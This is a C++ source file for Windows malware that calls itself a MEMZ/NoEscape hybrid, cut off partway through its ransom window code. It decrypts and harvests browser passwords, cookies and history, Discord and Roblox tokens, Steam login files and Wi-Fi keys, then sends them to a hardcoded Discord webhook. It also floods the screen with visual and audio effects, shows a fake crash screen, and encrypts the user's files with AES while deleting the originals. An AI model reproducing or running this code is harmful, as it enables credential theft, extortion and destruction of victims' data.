// ============================================================
//  troll.cpp — MEMZ / NoEscape hybride, x64
//  build: build.bat
// ============================================================
#define WIN32_LEAN_AND_MEAN
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <shlobj.h>
#include <shellapi.h>
#include <mmsystem.h>
#include <string>
#include <vector>
#include <set>
#include <algorithm>
#include <cstdio>
#include <cstdlib>

#pragma comment(lib,"user32.lib")
#pragma comment(lib,"gdi32.lib")
#pragma comment(lib,"winhttp.lib")
#pragma comment(lib,"bcrypt.lib")
#pragma comment(lib,"crypt32.lib")
#pragma comment(lib,"shell32.lib")
#pragma comment(lib,"advapi32.lib")
#pragma comment(lib,"winmm.lib")
#pragma comment(lib,"ole32.lib")

using namespace std;

// ------------------------------------------------------------
//  config
// ------------------------------------------------------------
static const wchar_t* WEBHOOK =
L"https://discord.com/api/webhooks/1581315147379515394/cq_aE8xmRuFOB3sf7VfSEuKyKuPflyLkFXxXx6Csder-vVtIkNpoE59NhA2UnkAVZiYP";

#define MELT_MS   25000
#define MAX_FILE  (25u*1024*1024)

static string  g_report;
static string  g_keyHex;
static BYTE    g_key[32];
static volatile bool g_meltStop = false;
static HWND    g_taskbar = NULL;
static wstring g_work;

// ------------------------------------------------------------
//  basis
// ------------------------------------------------------------
static void Rb(BYTE* p, size_t n){ BCryptGenRandom(NULL,p,(ULONG)n,BCRYPT_USE_SYSTEM_PREFERRED_RNG); }

static bool Sha256(const BYTE* in, DWORD n, BYTE out[32]){
    BCRYPT_ALG_HANDLE h; DWORD cb=0,sz=0;
    if(BCryptOpenAlgorithmProvider(&h,BCRYPT_SHA256_ALGORITHM,NULL,0)) return false;
    BCryptGetProperty(h,BCRYPT_OBJECT_LENGTH,(PUCHAR)&cb,sizeof(cb),&sz,0);
    vector<BYTE> obj(cb); BCRYPT_HASH_HANDLE hh;
    if(BCryptCreateHash(h,&hh,obj.data(),cb,NULL,0,0)){ BCryptCloseAlgorithmProvider(h,0); return false; }
    BCryptHashData(hh,(PUCHAR)in,n,0);
    BCryptFinishHash(hh,out,32,0);
    BCryptDestroyHash(hh); BCryptCloseAlgorithmProvider(h,0);
    return true;
}

static wstring Expand(const wchar_t* p){
    wchar_t b[MAX_PATH*2]={0};
    ExpandEnvironmentStringsW(p,b,MAX_PATH*2);
    return wstring(b);
}

static bool ReadAll(const wstring& p, vector<BYTE>& out){
    HANDLE h=CreateFileW(p.c_str(),GENERIC_READ,
        FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE,NULL,OPEN_EXISTING,0,NULL);
    if(h==INVALID_HANDLE_VALUE) return false;
    LARGE_INTEGER sz;
    if(!GetFileSizeEx(h,&sz)||sz.QuadPart>(LONGLONG)MAX_FILE*8){ CloseHandle(h); return false; }
    out.resize((size_t)sz.QuadPart);
    DWORD rd=0; BOOL ok=ReadFile(h,out.data(),(DWORD)out.size(),&rd,NULL);
    CloseHandle(h);
    if(!ok) return false;
    out.resize(rd); return true;
}

static bool ReadCopy(const wstring& p, vector<BYTE>& out){
    wchar_t t[MAX_PATH]={0}; GetTempPathW(MAX_PATH,t);
    wstring tmp=wstring(t)+L"~ns"+to_wstring(GetTickCount64())+L".tmp";
    if(!CopyFileW(p.c_str(),tmp.c_str(),FALSE)) return false;
    bool ok=ReadAll(tmp,out);
    DeleteFileW(tmp.c_str());
    return ok;
}

static bool WriteAll(const wstring& p, const BYTE* d, DWORD n){
    HANDLE h=CreateFileW(p.c_str(),GENERIC_WRITE,0,NULL,CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,NULL);
    if(h==INVALID_HANDLE_VALUE) return false;
    DWORD w=0; BOOL ok=WriteFile(h,d,n,&w,NULL);
    CloseHandle(h); return ok&&w==n;
}

static string JStr(const string& s){
    string o="\"";
    for(char c: s){
        if(c=='"') o+="\\\"";
        else if(c=='\\') o+="\\\\";
        else if(c=='\n') o+="\\n";
        else if(c=='\r') o+="";
        else if((unsigned char)c<0x20) o+=' ';
        else o+=c;
    }
    return o+"\"";
}

static void Post(const string& msg){
    wstring u(WEBHOOK);
    size_t s=u.find(L"://"); if(s==wstring::npos) return;
    size_t sl=u.find(L'/',s+3); if(sl==wstring::npos) return;
    wstring host=u.substr(s+3,sl-s-3), path=u.substr(sl);

    HINTERNET hs=WinHttpOpen(L"Mozilla/5.0",WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,NULL,NULL,0);
    if(!hs) return;
    WinHttpSetTimeouts(hs,8000,8000,8000,8000);
    HINTERNET hc=WinHttpConnect(hs,host.c_str(),INTERNET_DEFAULT_HTTPS_PORT,0);
    HINTERNET hr=WinHttpOpenRequest(hc,L"POST",path.c_str(),NULL,NULL,NULL,WINHTTP_FLAG_SECURE);
    wstring hdr=L"Content-Type: application/json\r\n";
    string body="{\"content\":"+JStr(msg)+"}";
    WinHttpSendRequest(hr,hdr.c_str(),-1,(LPVOID)body.data(),(DWORD)body.size(),(DWORD)body.size(),0);
    WinHttpReceiveResponse(hr,NULL);
    WinHttpCloseHandle(hr); WinHttpCloseHandle(hc); WinHttpCloseHandle(hs);
}

static void Exfil(const string& s){
    for(size_t i=0;i<s.size();i+=1800){
        Post(s.substr(i,1800));
        Sleep(700);
    }
}

// ------------------------------------------------------------
//  crypto
// ------------------------------------------------------------
static bool B64Dec(const string& in, vector<BYTE>& out){
    DWORD n=0;
    if(!CryptStringToBinaryA(in.c_str(),(DWORD)in.size(),CRYPT_STRING_BASE64,NULL,&n,NULL,NULL)) return false;
    out.resize(n);
    return CryptStringToBinaryA(in.c_str(),(DWORD)in.size(),CRYPT_STRING_BASE64,out.data(),&n,NULL,NULL)!=0;
}

static bool DpapiDec(const BYTE* in, DWORD n, vector<BYTE>& out){
    DATA_BLOB di{(DWORD)n,(BYTE*)in}, dout{0,0};
    if(!CryptUnprotectData(&di,NULL,NULL,NULL,NULL,0,&dout)) return false;
    out.assign(dout.pbData,dout.pbData+dout.cbData);
    LocalFree(dout.pbData);
    return true;
}

static bool AesCbc(BYTE* key, BYTE ivIn[16], BYTE* d, DWORD n, bool enc, vector<BYTE>& out){
    BCRYPT_ALG_HANDLE h; BCRYPT_KEY_HANDLE hk; DWORD cb=0,sz=0,need=0;
    if(BCryptOpenAlgorithmProvider(&h,BCRYPT_AES_ALGORITHM,NULL,0)) return false;
    BCryptSetProperty(h,BCRYPT_CHAINING_MODE,(PUCHAR)BCRYPT_CHAIN_MODE_CBC,
        sizeof(BCRYPT_CHAIN_MODE_CBC),0);
    BCryptGetProperty(h,BCRYPT_OBJECT_LENGTH,(PUCHAR)&cb,sizeof(cb),&sz,0);
    vector<BYTE> obj(cb);
    if(BCryptGenerateSymmetricKey(h,&hk,obj.data(),cb,key,32,0)){
        BCryptCloseAlgorithmProvider(h,0); return false;
    }
    BYTE iv[16]; memcpy(iv,ivIn,16);
    out.resize(n+32);
    NTSTATUS st;
    if(enc)
        st=BCryptEncrypt(hk,d,n,NULL,iv,16,out.data(),(ULONG)out.size(),&need,BCRYPT_BLOCK_PADDING);
    else
        st=BCryptDecrypt(hk,d,n,NULL,iv,16,out.data(),(ULONG)out.size(),&need,BCRYPT_BLOCK_PADDING);
    BCryptDestroyKey(hk); BCryptCloseAlgorithmProvider(h,0);
    if(st) return false;
    out.resize(need); return true;
}

static bool GcmDec(BYTE* key, BYTE* nonce, BYTE* ct, DWORD n, vector<BYTE>& out){
    if(n<16) return false;
    DWORD dl=n-16;
    BCRYPT_ALG_HANDLE h; BCRYPT_KEY_HANDLE hk; DWORD cb=0,sz=0,need=0;
    if(BCryptOpenAlgorithmProvider(&h,BCRYPT_AES_ALGORITHM,NULL,0)) return false;
    BCryptSetProperty(h,BCRYPT_CHAINING_MODE,(PUCHAR)BCRYPT_CHAIN_MODE_GCM,
        sizeof(BCRYPT_CHAIN_MODE_GCM),0);
    BCryptGetProperty(h,BCRYPT_OBJECT_LENGTH,(PUCHAR)&cb,sizeof(cb),&sz,0);
    vector<BYTE> obj(cb);
    if(BCryptGenerateSymmetricKey(h,&hk,obj.data(),cb,key,32,0)){
        BCryptCloseAlgorithmProvider(h,0); return false;
    }
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
    BCRYPT_INIT_AUTH_MODE_INFO(ai);
    ai.pbNonce=nonce; ai.cbNonce=12;
    ai.pbTag=ct+dl;   ai.cbTag=16;
    out.resize(dl+16);
    NTSTATUS st=BCryptDecrypt(hk,ct,dl,&ai,NULL,0,out.data(),(ULONG)out.size(),&need,0);
    BCryptDestroyKey(hk); BCryptCloseAlgorithmProvider(h,0);
    if(st) return false;
    out.resize(need); return true;
}

// ------------------------------------------------------------
//  scanners
// ------------------------------------------------------------
static inline bool Tc(unsigned char c){ return isalnum(c)||c=='-'||c=='_'; }

static string RunBefore(const vector<BYTE>& b, size_t off, bool url){
    string r; size_t i=off;
    while(i>0 && off-i<400){
        i--;
        if(b[i]<0x20||b[i]>0x7e) break;
        r.insert(r.begin(),(char)b[i]);
    }
    size_t p;
    if(url){ if((p=r.rfind("http"))!=string::npos) return r.substr(p); return ""; }
    if((p=r.rfind('\x01'))!=string::npos) r=r.substr(p+1);
    if(r.size()>64) r=r.substr(r.size()-64);
    return r;
}

static string RunAfter(const vector<BYTE>& b, size_t off){
    string r; size_t i=off;
    while(i<b.size() && i-off<200){
        unsigned char c=b[i];
        if(c<0x20||c>0x7e||c=='"'||c=='\\') break;
        r+=(char)c; i++;
    }
    return r;
}

static void ScanTokens(const vector<BYTE>& b, set<string>& out){
    string s((char*)b.data(),b.size());
    for(size_t i=0;i+32<s.size();i++){
        size_t a=i;
        while(a<s.size()&&Tc((unsigned char)s[a])) a++;
        size_t l1=a-i;
        if(l1<24||l1>30) continue;
        if(a>=s.size()||s[a]!='.') continue;
        size_t bs=a+1,bb=bs;
        while(bb<s.size()&&Tc((unsigned char)s[bb])) bb++;
        size_t l2=bb-bs;
        if(l2<5||l2>10) continue;
        if(bb>=s.size()||s[bb]!='.') continue;
        size_t cs=bb+1,cc=cs;
        while(cc<s.size()&&Tc((unsigned char)s[cc])) cc++;
        size_t l3=cc-cs;
        if(l3<25||l3>120) continue;
        out.insert(s.substr(i,cc-i)); i=cc;
    }
    size_t p=0;
    while((p=s.find("mfa.",p))!=string::npos){
        size_t e=p+4;
        while(e<s.size()&&Tc((unsigned char)s[e])) e++;
        if(e-(p+4)>=80) out.insert(s.substr(p,e-p));
        p=e+1;
    }
    p=0;
    while((p=s.find("dQw4w9WgXcQ:",p))!=string::npos){
        size_t e=p+12;
        while(e<s.size()&&(isalnum((unsigned char)s[e])||s[e]=='/'||s[e]=='+'||s[e]=='=')) e++;
        if(e-(p+12)>40) out.insert("\x02"+s.substr(p+12,e-(p+12)));
        p=e+1;
    }
}

// ------------------------------------------------------------
//  browsers
// ------------------------------------------------------------
struct BROWSER{ const wchar_t* name; const wchar_t* path; };

static BROWSER g_browsers[]={
    {L"Chrome", L"%LOCALAPPDATA%\\Google\\Chrome\\User Data"},
    {L"Edge",   L"%LOCALAPPDATA%\\Microsoft\\Edge\\User Data"},
    {L"Brave",  L"%LOCALAPPDATA%\\BraveSoftware\\Brave-Browser\\User Data"},
};

static bool ChromeKey(const wstring& root, BYTE key[32]){
    vector<BYTE> ls;
    if(!ReadCopy(root+L"\\Local State",ls)) return false;
    string s((char*)ls.data(),ls.size());
    size_t p=s.find("\"encrypted_key\":\"");
    if(p==string::npos) return false;
    p+=17; size_t e=s.find('"',p);
    if(e==string::npos) return false;
    vector<BYTE> raw;
    if(!B64Dec(s.substr(p,e-p),raw)||raw.size()<10) return false;
    vector<BYTE> plain;
    if(!DpapiDec(raw.data()+5,(DWORD)raw.size()-5,plain)) return false;
    if(plain.size()<32) return false;
    memcpy(key,plain.data(),32);
    return true;
}

static void ScanRows(const wstring& file, BYTE* key, const char* label, int cap){
    vector<BYTE> b;
    if(!ReadCopy(file,b)||b.size()<32) return;
    int n=0;
    for(size_t i=0;i+30<b.size()&&n<cap;i++){
        if(b[i]!='v'||b[i+1]!='1'||(b[i+2]!='0'&&b[i+2]!='1')) continue;
        BYTE* nonce=b.data()+i+3;
        BYTE* ct=b.data()+i+15;
        DWORD avail=(DWORD)(b.size()-(i+15));
        if(avail<32) break;
        // schat ciphertext lengte: tot volgende rij-marker of max 512
        DWORD len=avail>512?512:avail;
        vector<BYTE> plain;
        if(!GcmDec(key,nonce,ct,len,plain)) continue;
        string host=RunBefore(b,i,true);
        string user=RunAfter(b,i+15+len);
        string val((char*)plain.data(),plain.size());
        for(char& c: val) if(c<0x20||c>0x7e) c='?';
        g_report+=string("[")+label+"] "+host+" | "+user+" | "+val.substr(0,120)+"\n";
        n++; i+=15+len;
    }
}

static void ScanHistory(const wstring& file, const char* label){
    vector<BYTE> b;
    if(!ReadCopy(file,b)) return;
    string s((char*)b.data(),b.size());
    set<string> seen; int n=0;
    size_t p=0;
    while((p=s.find("http",p))!=string::npos&&n<40){
        size_t e=p;
        while(e<s.size()&&e-p<300&&s[e]>0x20&&s[e]<0x7f) e++;
        string u=s.substr(p,e-p);
        if(u.size()>12&&seen.insert(u).second){
            g_report+=string("[")+label+"] "+u+"\n"; n++;
        }
        p=e+1;
    }
}

static void DoBrowsers(){
    for(auto& br: g_browsers){
        wstring root=Expand(br.path);
        if(GetFileAttributesW(root.c_str())==INVALID_FILE_ATTRIBUTES) continue;
        BYTE key[32];
        if(!ChromeKey(root,key)) continue;
        for(int p=0;p<6;p++){
            wstring prof = p==0 ? root+L"\\Default" : root+L"\\Profile "+to_wstring(p);
            if(GetFileAttributesW(prof.c_str())==INVALID_FILE_ATTRIBUTES) continue;
            ScanRows(prof+L"\\Login Data",key,"PASS",60);
            ScanRows(prof+L"\\Network\\Cookies",key,"COOK",120);
            ScanHistory(prof+L"\\History",  "HIST");
        }
    }
}

static void DoDiscord(){
    const wchar_t* dirs[]={
        L"%APPDATA%\\discord\\Local Storage\\leveldb",
        L"%APPDATA%\\discordptb\\Local Storage\\leveldb",
        L"%APPDATA%\\discordcanary\\Local Storage\\leveldb"
    };
    set<string> toks;
    for(auto d: dirs){
        wstring dir=Expand(d);
        WIN32_FIND_DATAW fd;
        HANDLE h=FindFirstFileW((dir+L"\\*").c_str(),&fd);
        if(h==INVALID_HANDLE_VALUE) continue;
        do{
            if(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY) continue;
            vector<BYTE> b;
            if(!ReadCopy(dir+L"\\"+fd.cFileName,b)) continue;
            ScanTokens(b,toks);
        }while(FindNextFileW(h,&fd));
        FindClose(h);
    }
    for(auto& t: toks){
        string v=t;
        if(v[0]=='\x02'){
            vector<BYTE> raw,plain;
            if(B64Dec(v.substr(1),raw)&&DpapiDec(raw.data(),(DWORD)raw.size(),plain))
                v.assign((char*)plain.data(),plain.size());
            else continue;
        }
        g_report+="[DISCORD] "+v+"\n";
    }
}

static void DoRoblox(){
    wstring f=Expand(L"%LOCALAPPDATA%\\Roblox\\LocalStorage\\robloxcookies.dat");
    vector<BYTE> b;
    if(!ReadCopy(f,b)) return;
    string s((char*)b.data(),b.size());
    size_t p=0;
    while((p=s.find("_|WARNING",p))!=string::npos){
        size_t e=p;
        while(e<s.size()&&e-p<3000&&s[e]>0x20&&s[e]<0x7f) e++;
        if(e-p>100) g_report+="[ROBLOX] "+s.substr(p,e-p)+"\n";
        p=e+1;
    }
    p=0;
    while((p=s.find(".ROBLOSECURITY",p))!=string::npos){
        size_t e=p+15;
        while(e<s.size()&&(s[e]==' '||s[e]=='='||s[e]=='\t')) e++;
        string v=RunAfter(b,e);
        if(v.size()>40) g_report+="[ROBLOX] "+v+"\n";
        p=e+1;
    }
}

static void DoFirefox(){
    wstring base=Expand(L"%APPDATA%\\Mozilla\\Firefox\\Profiles");
    WIN32_FIND_DATAW fd;
    HANDLE h=FindFirstFileW((base+L"\\*").c_str(),&fd);
    if(h==INVALID_HANDLE_VALUE) return;
    do{
        if(!(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY)) continue;
        wstring prof=base+L"\\"+fd.cFileName;
        ScanHistory(prof+L"\\places.sqlite","FFHIST");
        vector<BYTE> b;
        if(ReadCopy(prof+L"\\logins.json",b)){
            string s((char*)b.data(),b.size());
            size_t p=0;
            while((p=s.find("\"hostname\":\"",p))!=string::npos){
                p+=12; size_t e=s.find('"',p);
                if(e==string::npos) break;
                g_report+="[FFLOGIN] "+s.substr(p,e-p)+"\n";
                p=e+1;
            }
        }
    }while(FindNextFileW(h,&fd));
    FindClose(h);
}

static void DoSteam(){
    wstring vdf=Expand(L"%ProgramFiles(x86)%\\Steam\\config\\loginusers.vdf");
    vector<BYTE> b;
    if(ReadAll(vdf,b)) g_report+="[STEAM]\n"+string((char*)b.data(),b.size())+"\n";
    WIN32_FIND_DATAW fd;
    HANDLE h=FindFirstFileW(Expand(L"%ProgramFiles(x86)%\\Steam\\config\\ssfn*").c_str(),&fd);
    if(h==INVALID_HANDLE_VALUE) return;
    do{ g_report+="[SSFN] "+string(fd.cFileName,fd.cFileName+wcslen(fd.cFileName))+"\n"; }
    while(FindNextFileW(h,&fd));
    FindClose(h);
}

static string RunCmd(const wstring& cmd){
    wchar_t tmp[MAX_PATH]={0}; GetTempPathW(MAX_PATH,tmp);
    wstring out=wstring(tmp)+L"~ns"+to_wstring(GetTickCount64())+L".txt";
    wstring full=L"cmd.exe /c "+cmd+L" > \""+out+L"\" 2>&1";
    STARTUPINFOW si{sizeof(si)};
    PROCESS_INFORMATION pi{};
    if(CreateProcessW(NULL,(LPWSTR)full.c_str(),NULL,NULL,FALSE,CREATE_NO_WINDOW,NULL,NULL,&si,&pi)){
        WaitForSingleObject(pi.hProcess,15000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
    vector<BYTE> b; string r;
    if(ReadAll(out,b)) r.assign((char*)b.data(),b.size());
    DeleteFileW(out.c_str());
    return r;
}

static void DoWiFi(){
    string profs=RunCmd(L"netsh wlan show profiles");
    size_t p=0;
    while((p=profs.find("All User Profile",p))!=string::npos){
        size_t c=profs.find(':',p);
        if(c==string::npos) break;
        size_t e=profs.find('\n',c);
        if(e==string::npos) break;
        string name=profs.substr(c+1,e-c-1);
        while(!name.empty()&&(name[0]==' '||name[0]=='\r')) name.erase(0,1);
        while(!name.empty()&&(name.back()=='\r'||name.back()==' ')) name.pop_back();
        if(!name.empty()){
            wstring q=L"netsh wlan show profile name=\""+wstring(name.begin(),name.end())+L"\" key=clear";
            string r=RunCmd(q);
            size_t k=r.find("Key Content");
            if(k!=string::npos){
                size_t c2=r.find(':',k);
                size_t e2=r.find('\n',c2);
                if(c2!=string::npos&&e2!=string::npos){
                    string pw=r.substr(c2+1,e2-c2-1);
                    while(!pw.empty()&&(pw[0]==' '||pw[0]=='\r')) pw.erase(0,1);
                    while(!pw.empty()&&(pw.back()=='\r'||pw.back()==' ')) pw.pop_back();
                    g_report+="[WIFI] "+name+" : "+pw+"\n";
                }
            }
        }
        p=e+1;
    }
}

// ------------------------------------------------------------
//  melt
// ------------------------------------------------------------
static const wchar_t* g_pops[]={
    L"trolled :)", L"your files are gone", L"MEMZ was here",
    L"stop clicking", L"no escape", L"did you back up?",
    L"nice desktop", L"this is fine", L"almost done"
};

static DWORD WINAPI PopThread(LPVOID){
    while(!g_meltStop){
        Sleep(1400);
        if(g_meltStop) break;
        MessageBoxW(NULL,g_pops[rand()%9],L"troll.exe",MB_OK|MB_ICONWARNING|MB_TOPMOST);
    }
    return 0;
}

static DWORD WINAPI AudioThread(LPVOID){
    const wchar_t* wavs[]={
        L"SystemHand", L"SystemQuestion", L"SystemExclamation",
        L"SystemAsterisk", L"notify.wav"
    };
    while(!g_meltStop){
        int f=200+rand()%2400;
        Beep(f,60+rand()%140);
        if(rand()%10==0){
            PlaySoundW(wavs[rand()%5],NULL,SND_ALIAS|SND_ASYNC);
        }
        Sleep(40);
    }
    PlaySoundW(NULL,NULL,0);
    return 0;
}

static DWORD WINAPI MeltThread(LPVOID){
    HDC sc=GetDC(NULL);
    int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);
    HDC mem=CreateCompatibleDC(sc);
    HBITMAP bmp=CreateCompatibleBitmap(sc,W,H);
    SelectObject(mem,bmp);
    BitBlt(mem,0,0,W,H,sc,0,0,SRCCOPY);

    const DWORD rops[]={SRCCOPY,SRCINVERT,SRCAND,SRCPAINT,NOTSRCCOPY,BLACKNESS,WHITENESS};
    ULONGLONG start=GetTickCount64();
    int tick=0;

    while(!g_meltStop){
        int bw=40+rand()%220, bh=8+rand()%90;
        int sx=rand()%(W-bw>0?W-bw:1), sy=rand()%(H-bh>0?H-bh:1);
        int dx=rand()%(W-bw>0?W-bw:1), dy=rand()%(H-bh>0?H-bh:1);
        BitBlt(sc,dx,dy,bw,bh,mem,sx,sy,rops[rand()%7]);

        if(rand()%6==0){
            wchar_t t[64];
            wsprintfW(t,L"0x%08X",rand()*rand());
            SetBkMode(sc,TRANSPARENT);
            SetTextColor(sc,RGB(rand()%256,rand()%256,rand()%256));
            TextOutW(sc,rand()%W,rand()%H,t,lstrlenW(t));
        }
        if(rand()%8==0) SetCursorPos(rand()%W,rand()%H);
        if(++tick%240==0){
            BitBlt(mem,0,0,W,H,sc,0,0,SRCCOPY);
            if(rand()%2) BitBlt(sc,0,0,W,H,sc,0,0,NOTSRCCOPY);
        }
        Sleep(6);
        if(GetTickCount64()-start>(ULONGLONG)MELT_MS) g_meltStop=true;
    }
    g_meltStop=true;
    DeleteObject(bmp); DeleteDC(mem); ReleaseDC(NULL,sc);
    return 0;
}

static void Bsod(int ms){
    int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);
    HDC sc=GetDC(NULL);
    HBRUSH b=CreateSolidBrush(RGB(0,90,158));
    RECT r{0,0,W,H};
    FillRect(sc,&r,b);
    DeleteObject(b);

    HFONT f1=CreateFontW(110,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Segoe UI");
    HFONT f2=CreateFontW(26,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Segoe UI");
    HGDIOBJ old=SelectObject(sc,f1);
    SetBkMode(sc,TRANSPARENT);
    SetTextColor(sc,RGB(255,255,255));
    TextOutW(sc,W/2-60,H/2-140,L":(",3);
    SelectObject(sc,f2);
    TextOutW(sc,W/2-260,H/2,L"Your PC ran into a problem and needs to restart.",46);
    TextOutW(sc,W/2-260,H/2+40,L"We're just collecting some error info, and then we'll",52);
    TextOutW(sc,W/2-260,H/2+80,L"encrypt your files for you.",27);
    Sleep(ms);
    SelectObject(sc,old);
    DeleteObject(f1); DeleteObject(f2);
    ReleaseDC(NULL,sc);
}

// ------------------------------------------------------------
//  file encryptie
// ------------------------------------------------------------
static const wchar_t* g_ext[]={
    L".txt",L".doc",L".docx",L".xls",L".xlsx",L".ppt",L".pptx",L".pdf",
    L".jpg",L".jpeg",L".png",L".gif",L".bmp",L".mp3",L".mp4",L".mkv",
    L".zip",L".rar",L".7z",L".psd",L".ai",L".svg",L".csv",L".json",
    L".cpp",L".h",L".cs",L".py",L".js",L".html",L".css",L".sql",
    L".db",L".dat",L".iso",L".ps1",L".vbs",L".bat"
};

static bool OkExt(const wstring& p){
    size_t d=p.find_last_of(L'.');
    if(d==wstring::npos) return false;
    wstring e=p.substr(d);
    for(auto& x: e) e=towlower(e[0]),x; // no-op fix below
    for(wchar_t& c: e) c=(wchar_t)towlower(c);
    for(auto x: g_ext) if(e==x) return true;
    return false;
}

static bool SkipDir(const wstring& n){
    return n==L"AppData"||n==L"node_modules"||n==L".git"||n==L"$RECYCLE.BIN"
        ||n==L"Windows"||n==L"Program Files"||n==L"Program Files (x86)";
}

static int g_count=0;

static void EncWalk(const wstring& dir){
    WIN32_FIND_DATAW fd;
    HANDLE h=FindFirstFileW((dir+L"\\*").c_str(),&fd);
    if(h==INVALID_HANDLE_VALUE) return;
    do{
        if(fd.cFileName[0]==L'.') continue;
        wstring full=dir+L"\\"+fd.cFileName;
        if(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY){
            if(!SkipDir(fd.cFileName)) EncWalk(full);
            continue;
        }
        if(!OkExt(full)) continue;
        if(fd.nFileSizeHigh||fd.nFileSizeLow>MAX_FILE||fd.nFileSizeLow<8) continue;

        vector<BYTE> in;
        if(!ReadAll(full,in)) continue;
        BYTE iv[16]; Rb(iv,16);
        vector<BYTE> ct;
        if(!AesCbc(g_key,iv,in.data(),(DWORD)in.size(),true,ct)) continue;

        vector<BYTE> outv;
        outv.insert(outv.end(),iv,iv+16);
        outv.insert(outv.end(),ct.begin(),ct.end());
        if(WriteAll(full+L".NoEsc",outv.data(),(DWORD)outv.size()))
            DeleteFileW(full.c_str());
        g_count++;
    }while(FindNextFileW(h,&fd));
    FindClose(h);
}

static void DecWalk(const wstring& dir){
    WIN32_FIND_DATAW fd;
    HANDLE h=FindFirstFileW((dir+L"\\*").c_str(),&fd);
    if(h==INVALID_HANDLE_VALUE) return;
    do{
        if(fd.cFileName[0]==L'.') continue;
        wstring full=dir+L"\\"+fd.cFileName;
        if(fd.dwFileAttributes&FILE_ATTRIBUTE_DIRECTORY){
            if(!SkipDir(fd.cFileName)) DecWalk(full);
            continue;
        }
        size_t d=full.find_last_of(L'.');
        if(d==wstring::npos||full.substr(d)!=L".NoEsc") continue;

        vector<BYTE> in;
        if(!ReadAll(full,in)||in.size()<17) continue;
        BYTE iv[16]; memcpy(iv,in.data(),16);
        vector<BYTE> pt;
        if(!AesCbc(g_key,iv,in.data()+16,(DWORD)in.size()-16,false,pt)) continue;
        wstring orig=full.substr(0,d);
        if(WriteAll(orig,pt.data(),(DWORD)pt.size()))
            DeleteFileW(full.c_str());
    }while(FindNextFileW(h,&fd));
    FindClose(h);
}

static void Progress(const wchar_t* msg){
    HDC sc=GetDC(NULL);
    int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);
    HBRUSH b=CreateSolidBrush(RGB(8,8,12));
    RECT r{0,0,W,H};
    FillRect(sc,&r,b);
    DeleteObject(b);
    HFONT f=CreateFontW(30,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Consolas");
    HGDIOBJ o=SelectObject(sc,f);
    SetBkMode(sc,TRANSPARENT);
    SetTextColor(sc,RGB(0,255,120));
    TextOutW(sc,60,H/2-20,msg,lstrlenW(msg));
    SelectObject(sc,o);
    DeleteObject(f);
    ReleaseDC(NULL,sc);
}

// ------------------------------------------------------------
//  ransom window
// ------------------------------------------------------------
static HWND g_edit=NULL, g_win=NULL;
static bool g_busy=false;

static void TryUnlock(){
    if(g_busy) return;
    wchar_t buf[128]={0};
    GetWindowTextW(g_edit,buf,127);
    string t;
    for(wchar_t c: wstring(buf)) t+=(char)towlower(c);

    if(t!=g_keyHex){
        SetWindowTextW(g_edit,L"");
        for(int i=0;i<3;i++){
            RECT r; GetWindowRect(g_win,&r);
            SetWindowPos(g_win,NULL,r.left+14,r.top,0,0,SWP_NOSIZE|SWP_NOZORDER);
            Sleep(35);
            SetWindowPos(g_win,NULL,r.left-14,r.top,0,0,SWP_NOSIZE|SWP_NOZORDER);
            Sleep(35);
            SetWindowPos(g_win,NULL,r.left,r.top,0,0,SWP_NOSIZE|SWP_NOZORDER);
            Sleep(35);
        }
        return;
    }

    g_busy=true;
    Progress(L"Decrypting...");
    wchar_t up[MAX_PATH]={0};
    SHGetFolderPathW(NULL,CSIDL_PROFILE,0,0,up);
    DecWalk(up);
    MessageBoxW(NULL,L"your files has been decrypted",L"troll.exe",MB_OK|MB_ICONINFORMATION);
    ShowWindow(g_taskbar,SW_SHOW);
    ExitProcess(0);
}

static LRESULT CALLBACK EditProc(HWND h,UINT m,WPARAM w,LPARAM l){
    if(m==WM_CHAR&&w==VK_RETURN){ TryUnlock(); return 0; }
    return CallWindowProcW((WNDPROC)GetWindowLongPtrW(h,GWLP_USERDATA),h,m,w,l);
}

static LRESULT CALLBACK RansomProc(HWND h,UINT m,WPARAM w,LPARAM l){
    switch(m){
    case WM_CREATE:{
        g_win=h;
        int W=GetSystemMetrics(SM_CXSCREEN), H=GetSystemMetrics(SM_CYSCREEN);

        HFONT big=CreateFontW(46,0,0,0,FW_BOLD,0,0,0,0,0,0,0,0,L"Consolas");
        HFONT mid=CreateFontW(22,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Consolas");
        HFONT inp=CreateFontW(26,0,0,0,FW_NORMAL,0,0,0,0,0,0,0,0,L"Consolas");

        HWND t1=CreateWindowW(L"STATIC",L"YOUR FILES HAS BEEN ENCRYPTED",
            WS_CHILD|WS_VISIBLE|SS_CENTER,0,H/2-180,W,60,h,NULL,NULL,NULL);
        SendMessageW(t1,WM_SETFONT,(WPARAM)big,TRUE);

        wchar_t sub[128];
        wsprintfW(sub,L"%d files. no escape.",g_count);
        HWND t2=CreateWindowW(L"STATIC",sub,WS_CHILD|WS_VISIBLE|SS_CENTER,
            0,H/2-100,W,40,h,NULL,NULL,NULL);
        SendMessageW(t2,WM_SETFONT,(WPARAM)mid,TRUE);

        HWND t3=CreateWindowW(L"STATIC",L"enter key to unlock files",
            WS_CHILD|WS_VISIBLE|SS_CENTER,0,H/2-40,W,40,h,NULL,NULL,NULL);
        SendMessageW(t3,WM_SETFONT,(WPARAM)mid,TRUE);

        g_edit=CreateWindowW(L"EDIT",L"",
            WS_CHILD|WS_VISIBLE|ES_CENTER|WS_BORDER,
            W/2-220,H/2+20,440,46,h,NULL,NULL,NULL);
        SendMessageW(g_edit,WM_SETFONT,(WPARAM)inp,TRUE);
        SetWindowLongPtrW(g_edit,GWLP_USERDATA,
